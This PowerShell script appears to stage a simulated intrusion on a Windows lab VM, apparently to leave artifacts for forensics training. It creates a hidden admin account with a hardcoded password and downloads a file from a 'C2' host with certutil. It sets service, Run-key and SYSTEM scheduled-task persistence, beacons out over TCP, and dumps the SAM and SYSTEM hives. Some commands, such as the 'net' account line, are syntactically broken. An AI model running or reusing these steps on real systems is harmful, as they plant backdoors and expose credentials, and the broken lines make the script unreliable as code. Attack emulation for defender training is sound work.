# FORSe lab scenario: simulated intrusion on the Windows 10 lab VM.
# Runs in one PowerShell session over SSH (admin «redacted:secret-source»).
$ErrorActionPreference = 'Continue'
$ProgressPreference = 'SilentlyContinue'
$T = 'C:\ProgramData\Temp\Support'
$C2 = '10.10.10.254'

function Step($name) { "### $name" }

Step '1 recon'
New-Item -ItemType Directory -Force -Path 'C:\ProgramData\Temp' | Out-Null
whoami /all > 'C:\ProgramData\Temp\recon.txt'

Step '2 local account svc_backup + Administrators'
net $env:USERNAME svc_backup 'P@ssw0rd123!' /add /expires:never /fullname:"Backup Service" 2>&1 | Out-String
Add-LocalGroupMember -SID S-1-5-32-544 -Member 'DESKTOP-MHO83TM\svc_backup' 2>&1 | Out-String

Step '3 payload drop'
New-Item -ItemType Directory -Force -Path $T | Out-Null
@"
@echo off
echo %DATE% %TIME% > $T\beacon.txt
"@ | Set-Content -Path "$T\run.bat" -Encoding ASCII
'benchmark payload' | Set-Content -Path "$T\agent.txt" -Encoding ASCII

Step '4 download via certutil from internal C2'
certutil -urlcache -f "http://$C2`:8088/fake.bin" "$T\fake.bin" 2>&1 | Select-Object -Last 3 | Out-String

Step '5 service persistence'
sc.exe create SupportSvc binPath= "$T\run.bat" start= auto DisplayName= "Support Service" 2>&1 | Out-String
sc.exe start SupportSvc 2>&1 | Out-String

Step '6 HKCU Run key'
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v SupportSync /d "$T\run.bat" /f 2>&1 | Out-String

Step '7 scheduled task'
schtasks /create /tn "Microsoft\Windows\UpdateCheck" /tr "$T\run.bat" /sc minute /mo 60 /ru SYSTEM /f 2>&1 | Out-String

Step '8 outbound C2 connection'
try {
  $c = New-Object Net.Sockets.TcpClient
  $c.Connect($C2, 7070)
  $s = $c.GetStream(); $b = [Text.Encoding]::ASCII.GetBytes("beacon`n"); $s.Write($b, 0, $b.Length)
  Start-Sleep -Milliseconds 300
  $c.Close()
  "connected $C2`:7070"
} catch { "c2 err: $($_.Exception.Message)" }

Step '9 failed logon burst'
for ($i = 0; $i -lt 3; $i++) {
  net use "\\127.0.0.1\IPC$" '/$($env:USERNAME):DESKTOP-MHO83TM\svc_backup' 'wrongpass' /persistent:no 2>&1 | Out-Null
}
net use "\\127.0.0.1\IPC$" /delete /y 2>&1 | Out-Null
'logon attempts done'

Step '10 registry hive save (credential access analogue)'
reg save HKLM\SAM "$T\sam.save" /y 2>&1 | Out-String
reg save HKLM\SYSTEM "$T\system.save" /y 2>&1 | Out-String

Step '11 done'
